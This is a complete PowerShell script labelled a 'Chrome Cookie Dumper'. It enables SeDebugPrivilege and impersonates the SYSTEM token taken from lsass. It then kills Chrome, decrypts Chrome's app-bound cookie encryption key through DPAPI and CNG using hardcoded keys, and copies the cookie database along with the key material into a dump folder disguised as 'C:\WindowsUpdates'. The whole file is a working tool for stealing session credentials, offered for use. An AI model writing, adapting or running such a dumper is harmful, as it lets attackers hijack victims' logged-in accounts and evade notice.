# Chrome Cookie Dumper - Exports key + encrypted cookies for offline decryption
#Requires -RunAsAdministrator

Add-Type -AssemblyName System.Security

# Add token manipulation functions
$tokenCode = @"
using System;
using System.Runtime.InteropServices;
using System.Diagnostics;

public class TokenHelper {
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);
    
    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Auto)]
    public static extern bool DuplicateTokenEx(
        IntPtr hExistingToken,
        uint dwDesiredAccess,
        IntPtr lpTokenAttributes,
        int ImpersonationLevel,
        int TokenType,
        out IntPtr phNewToken);
    
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool ImpersonateLoggedOnUser(IntPtr hToken);
    
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool RevertToSelf();
    
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);
    
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
    
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool AdjustTokenPrivileges(
        IntPtr TokenHandle,
        bool DisableAllPrivileges,
        ref TOKEN_PRIVILEGES NewState,
        int BufferLength,
        IntPtr PreviousState,
        IntPtr ReturnLength);
    
    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Auto)]
    public static extern bool LookupPrivilegeValue(string lpSystemName, string lpName, out LUID lpLuid);
    
    [StructLayout(LayoutKind.Sequential)]
    public struct LUID {
        public uint LowPart;
        public int HighPart;
    }
    
    [StructLayout(LayoutKind.Sequential)]
    public struct LUID_AND_ATTRIBUTES {
        public LUID Luid;
        public uint Attributes;
    }
    
    [StructLayout(LayoutKind.Sequential)]
    public struct TOKEN_PRIVILEGES {
        public uint PrivilegeCount;
        public LUID_AND_ATTRIBUTES Privileges;
    }
    
    public const uint TOKEN_DUPLICATE = 0x0002;
    public const uint TOKEN_IMPERSONATE = 0x0004;
    public const uint TOKEN_QUERY = 0x0008;
    public const uint TOKEN_ADJUST_PRIVILEGES = 0x0020;
    public const uint MAXIMUM_ALLOWED = 0x2000000;
    public const uint SE_PRIVILEGE_ENABLED = 0x00000002;
    
    public const uint PROCESS_QUERY_INFORMATION = 0x0400;
    public const uint PROCESS_QUERY_LIMITED_INFORMATION = 0x1000;
    
    public const int SecurityImpersonationLevel = 2;
    public const int TokenTypeImpersonation = 2;
    
    public static bool EnableDebugPrivilege() {
        IntPtr hToken;
        if (!OpenProcessToken(Process.GetCurrentProcess().Handle, 
            TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, out hToken))
            return false;
        
        LUID luid;
        if (!LookupPrivilegeValue(null, "SeDebugPrivilege", out luid)) {
            CloseHandle(hToken);
            return false;
        }
        
        TOKEN_PRIVILEGES tp = new TOKEN_PRIVILEGES();
        tp.PrivilegeCount = 1;
        tp.Privileges.Luid = luid;
        tp.Privileges.Attributes = SE_PRIVILEGE_ENABLED;
        
        bool result = AdjustTokenPrivileges(hToken, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
        CloseHandle(hToken);
        return result;
    }
    
    public static IntPtr GetSystemToken() {
        Process[] procs = Process.GetProcessesByName("lsass");
        if (procs.Length == 0) return IntPtr.Zero;
        
        int lsassPid = procs[0].Id;
        
        // Open process with PROCESS_QUERY_INFORMATION (required for OpenProcessToken)
        IntPtr hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, false, lsassPid);
        if (hProcess == IntPtr.Zero) {
            // Try with limited info as fallback
            hProcess = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, lsassPid);
            if (hProcess == IntPtr.Zero) return IntPtr.Zero;
        }
        
        IntPtr hToken;
        if (!OpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_IMPERSONATE | TOKEN_QUERY, out hToken)) {
            CloseHandle(hProcess);
            return IntPtr.Zero;
        }
        
        IntPtr hDupToken;
        if (!DuplicateTokenEx(hToken, MAXIMUM_ALLOWED, IntPtr.Zero, SecurityImpersonationLevel, TokenTypeImpersonation, out hDupToken)) {
            CloseHandle(hToken);
            CloseHandle(hProcess);
            return IntPtr.Zero;
        }
        
        CloseHandle(hToken);
        CloseHandle(hProcess);
        return hDupToken;
    }
}
"@

# Only compile if not already loaded (avoids error on script re-run)
if (-not ([System.Management.Automation.PSTypeName]'TokenHelper').Type) {
    try {
        Add-Type -TypeDefinition $tokenCode -Language CSharp
        Write-Host "[+] TokenHelper compiled successfully" -ForegroundColor Green
    } catch {
        Write-Host "[-] Failed to compile TokenHelper: $_" -ForegroundColor Red
        exit 1
    }
} else {
    Write-Host "[+] TokenHelper already loaded" -ForegroundColor Green
}

function Stop-ChromeProcesses {
    try {
        $chromeProcesses = Get-Process -Name "chrome" -ErrorAction SilentlyContinue
        if ($chromeProcesses) {
            $chromeProcesses | Stop-Process -Force
            Write-Host "[+] Terminated $($chromeProcesses.Count) Chrome process(es)" -ForegroundColor Green
            Start-Sleep -Seconds 1
        }
    } catch {
        Write-Host "[-] Error: $_" -ForegroundColor Red
    }
}

function Decrypt-CngKey {
    param([byte[]]$InputData)
    
    # Only compile if not already loaded
    if (-not ([System.Management.Automation.PSTypeName]'NCrypt').Type) {
        Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class NCrypt {
    [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)]
    public static extern int NCryptOpenStorageProvider(out IntPtr phProvider, string pszProviderName, int dwFlags);
    
    [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)]
    public static extern int NCryptOpenKey(IntPtr hProvider, out IntPtr phKey, string pszKeyName, int dwLegacyKeySpec, int dwFlags);
    
    [DllImport("ncrypt.dll")]
    public static extern int NCryptDecrypt(IntPtr hKey, byte[] pbInput, int cbInput, IntPtr pPaddingInfo, byte[] pbOutput, int cbOutput, out int pcbResult, int dwFlags);
    
    [DllImport("ncrypt.dll")]
    public static extern int NCryptFreeObject(IntPtr hObject);
    
    public const int NCRYPT_MACHINE_KEY_FLAG = 0x20;
    public const int NCRYPT_SILENT_FLAG = 0x40;
}
"@
    }
    
    $hProvider = [IntPtr]::Zero
    $hKey = [IntPtr]::Zero
    
    try {
        $status = [NCrypt]::NCryptOpenStorageProvider([ref]$hProvider, "Microsoft Software Key Storage Provider", 0)
        if ($status -ne 0) { throw "NCryptOpenStorageProvider failed: $status" }
        
        # Try user key store first (flags = 0)
        $status = [NCrypt]::NCryptOpenKey($hProvider, [ref]$hKey, "Google Chromekey1", 0, 0)
        
        if ($status -ne 0) {
            Write-Host "[*] User key store failed ($status), trying machine key store..." -ForegroundColor Yellow
            # Try machine key store (NCRYPT_MACHINE_KEY_FLAG = 0x20)
            $status = [NCrypt]::NCryptOpenKey($hProvider, [ref]$hKey, "Google Chromekey1", 0, 0x20)
        }
        
        if ($status -ne 0) {
            Write-Host "[*] Machine key store failed ($status), trying with silent flag..." -ForegroundColor Yellow
            # Try with silent flag
            $status = [NCrypt]::NCryptOpenKey($hProvider, [ref]$hKey, "Google Chromekey1", 0, 0x40)
        }
        
        if ($status -ne 0) { throw "NCryptOpenKey failed with all attempts. Last status: $status" }
        
        $cbResult = 0
        [NCrypt]::NCryptDecrypt($hKey, $InputData, $InputData.Length, [IntPtr]::Zero, $null, 0, [ref]$cbResult, 0x40) | Out-Null
        
        $output = New-Object byte[] $cbResult
        $status = [NCrypt]::NCryptDecrypt($hKey, $InputData, $InputData.Length, [IntPtr]::Zero, $output, $cbResult, [ref]$cbResult, 0x40)
        if ($status -ne 0) { throw "NCryptDecrypt failed: $status" }
        
        return $output[0..($cbResult-1)]
    } finally {
        if ($hKey -ne [IntPtr]::Zero) { [NCrypt]::NCryptFreeObject($hKey) | Out-Null }
        if ($hProvider -ne [IntPtr]::Zero) { [NCrypt]::NCryptFreeObject($hProvider) | Out-Null }
    }
}

function Unprotect-DpapiAsSystem {
    param([byte[]]$EncryptedData)
    
    # Enable SeDebugPrivilege
    Write-Host "[*] Enabling SeDebugPrivilege..." -ForegroundColor Cyan
    if (-not [TokenHelper]::EnableDebugPrivilege()) {
        throw "Failed to enable SeDebugPrivilege. Error: $([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())"
    }
    
    # Get SYSTEM token from lsass
    Write-Host "[*] Getting SYSTEM token from lsass.exe..." -ForegroundColor Cyan
    $systemToken = [TokenHelper]::GetSystemToken()
    if ($systemToken -eq [IntPtr]::Zero) {
        throw "Failed to get SYSTEM token. Error: $([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())"
    }
    
    try {
        # Impersonate SYSTEM
        Write-Host "[*] Impersonating SYSTEM..." -ForegroundColor Cyan
        if (-not [TokenHelper]::ImpersonateLoggedOnUser($systemToken)) {
            throw "Failed to impersonate SYSTEM. Error: $([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())"
        }
        
        # Now we're SYSTEM - call DPAPI
        Write-Host "[+] Running as SYSTEM, decrypting with DPAPI..." -ForegroundColor Green
        $decrypted = [System.Security.Cryptography.ProtectedData]::Unprotect(
            $EncryptedData, 
            $null, 
            [System.Security.Cryptography.DataProtectionScope]::LocalMachine
        )
        
        return $decrypted
    } finally {
        # Always revert to self
        [TokenHelper]::RevertToSelf() | Out-Null
        [TokenHelper]::CloseHandle($systemToken) | Out-Null
        Write-Host "[*] Reverted to original user context" -ForegroundColor Cyan
    }
}

function Export-ChromeCookieData {
    param(
        [string]$OutputDir = "$env:TEMP\chrome_dump"
    )
    
    # Create output directory
    New-Item -ItemType Directory -Path $OutputDir -Force | Out-Null
    
    $userProfile = $env:USERPROFILE
    $localStatePath = Join-Path $userProfile "AppData\Local\Google\Chrome\User Data\Local State"
    $cookieDbPath = Join-Path $userProfile "AppData\Local\Google\Chrome\User Data\Default\Network\Cookies"
    
    # Kill Chrome first
    Write-Host "[*] Terminating Chrome..." -ForegroundColor Cyan
    Stop-ChromeProcesses
    
    # Read Local State
    Write-Host "[*] Reading Local State..." -ForegroundColor Cyan
    $localState = Get-Content $localStatePath -Raw | ConvertFrom-Json
    $appBoundEncryptedKey = $localState.os_crypt.app_bound_encrypted_key
    
    if (-not $appBoundEncryptedKey) {
        Write-Host "[-] No app_bound_encrypted_key found" -ForegroundColor Red
        return
    }
    
    $keyBlobEncrypted = [Convert]::FromBase64String($appBoundEncryptedKey)
    
    # Verify APPB header
    if ([System.Text.Encoding]::ASCII.GetString($keyBlobEncrypted[0..3]) -ne "APPB") {
        Write-Host "[-] Invalid header" -ForegroundColor Red
        return
    }
    
    $keyBlobEncrypted = $keyBlobEncrypted[4..($keyBlobEncrypted.Length - 1)]
    
    # DPAPI decrypt as SYSTEM (impersonating lsass)
    Write-Host "[*] Decrypting with SYSTEM DPAPI (via lsass impersonation)..." -ForegroundColor Cyan
    try {
        $keyBlobSystemDecrypted = Unprotect-DpapiAsSystem -EncryptedData $keyBlobEncrypted
    } catch {
        Write-Host "[-] SYSTEM DPAPI failed: $_" -ForegroundColor Red
        
        # Export what we can
        $exportData = @{
            timestamp = (Get-Date -Format "o")
            hostname = $env:COMPUTERNAME
            username = $env:USERNAME
            app_bound_encrypted_key_base64 = $appBoundEncryptedKey
            error = "SYSTEM DPAPI decryption failed: $_"
        }
        
        $exportPath = Join-Path $OutputDir "dump_partial.json"
        $exportData | ConvertTo-Json -Depth 10 | Set-Content $exportPath
        Write-Host "[!] Partial dump saved to: $exportPath" -ForegroundColor Yellow
        return
    }
    
    # User DPAPI decrypt (this one uses current user's key)
    Write-Host "[*] Decrypting with User DPAPI..." -ForegroundColor Cyan
    $keyBlobUserDecrypted = [System.Security.Cryptography.ProtectedData]::Unprotect(
        $keyBlobSystemDecrypted, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser
    )
    
    # Parse key blob
    Write-Host "[*] Parsing key blob..." -ForegroundColor Cyan
    $offset = 0
    $headerLen = [BitConverter]::ToUInt32($keyBlobUserDecrypted, $offset); $offset += 4
    $header = $keyBlobUserDecrypted[$offset..($offset + $headerLen - 1)]; $offset += $headerLen
    $contentLen = [BitConverter]::ToUInt32($keyBlobUserDecrypted, $offset); $offset += 4
    $flag = $keyBlobUserDecrypted[$offset]; $offset += 1
    
    Write-Host "[+] Key flag: $flag" -ForegroundColor Green
    
    $keyData = @{
        flag = $flag
    }
    
    switch ($flag) {
        1 {
            $keyData['iv'] = [Convert]::ToBase64String($keyBlobUserDecrypted[$offset..($offset + 11)])
            $keyData['ciphertext'] = [Convert]::ToBase64String($keyBlobUserDecrypted[($offset + 12)..($offset + 43)])
            $keyData['tag'] = [Convert]::ToBase64String($keyBlobUserDecrypted[($offset + 44)..($offset + 59)])
            $keyData['aes_key_hex'] = "B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787"
        }
        2 {
            $keyData['iv'] = [Convert]::ToBase64String($keyBlobUserDecrypted[$offset..($offset + 11)])
            $keyData['ciphertext'] = [Convert]::ToBase64String($keyBlobUserDecrypted[($offset + 12)..($offset + 43)])
            $keyData['tag'] = [Convert]::ToBase64String($keyBlobUserDecrypted[($offset + 44)..($offset + 59)])
            $keyData['chacha_key_hex'] = "E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660"
        }
        3 {
            $encryptedAesKey = $keyBlobUserDecrypted[$offset..($offset + 31)]
            $keyData['iv'] = [Convert]::ToBase64String($keyBlobUserDecrypted[($offset + 32)..($offset + 43)])
            $keyData['ciphertext'] = [Convert]::ToBase64String($keyBlobUserDecrypted[($offset + 44)..($offset + 75)])
            $keyData['tag'] = [Convert]::ToBase64String($keyBlobUserDecrypted[($offset + 76)..($offset + 91)])
            $keyData['xor_key_hex'] = "CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390"
            
            # Decrypt the AES key with CNG while impersonating SYSTEM (like the Python script does)
            Write-Host "[*] Decrypting AES key with CNG (as SYSTEM)..." -ForegroundColor Cyan
            
            # Get SYSTEM token for CNG impersonation
            [TokenHelper]::EnableDebugPrivilege() | Out-Null
            $systemTokenCng = [TokenHelper]::GetSystemToken()
            
            if ($systemTokenCng -ne [IntPtr]::Zero) {
                try {
                    # Impersonate SYSTEM for CNG call
                    [TokenHelper]::ImpersonateLoggedOnUser($systemTokenCng) | Out-Null
                    Write-Host "[*] Impersonating SYSTEM for CNG..." -ForegroundColor Cyan
                    
                    $decryptedAesKey = Decrypt-CngKey -InputData ([byte[]]$encryptedAesKey)
                    $keyData['decrypted_aes_key_hex'] = [BitConverter]::ToString($decryptedAesKey).Replace('-','')
                    Write-Host "[+] CNG decryption successful" -ForegroundColor Green
                } catch {
                    Write-Host "[-] CNG decryption failed: $_" -ForegroundColor Red
                    $keyData['encrypted_aes_key'] = [Convert]::ToBase64String($encryptedAesKey)
                } finally {
                    [TokenHelper]::RevertToSelf() | Out-Null
                    [TokenHelper]::CloseHandle($systemTokenCng) | Out-Null
                    Write-Host "[*] Reverted from SYSTEM context" -ForegroundColor Cyan
                }
            } else {
                Write-Host "[-] Could not get SYSTEM token for CNG" -ForegroundColor Red
                $keyData['encrypted_aes_key'] = [Convert]::ToBase64String($encryptedAesKey)
            }
        }
    }
    
    # Copy cookies database
    Write-Host "[*] Copying cookies database..." -ForegroundColor Cyan
    $cookieDbDest = Join-Path $OutputDir "Cookies.db"
    Copy-Item $cookieDbPath $cookieDbDest -Force
    
    # Build export
    $exportData = @{
        timestamp = (Get-Date -Format "o")
        hostname = $env:COMPUTERNAME
        username = $env:USERNAME
        chrome_user_data_path = (Split-Path $localStatePath -Parent)
        key_data = $keyData
        cookies_db_path = $cookieDbDest
    }
    
    $exportPath = Join-Path $OutputDir "dump.json"
    $exportData | ConvertTo-Json -Depth 10 | Set-Content $exportPath
    
    Write-Host ""
    Write-Host "[+] ========== DUMP COMPLETE ==========" -ForegroundColor Green
    Write-Host "[+] Output directory: $OutputDir" -ForegroundColor Green
    Write-Host "[+] JSON dump: $exportPath" -ForegroundColor Green
    Write-Host "[+] Cookies DB: $cookieDbDest" -ForegroundColor Green
    Write-Host ""
    
    return $OutputDir
}

# Run the export
Export-ChromeCookieData -OutputDir "C:\WindowsUpdates\dump_$(Get-Date -Format 'yyyyMMdd_HHmmss')"
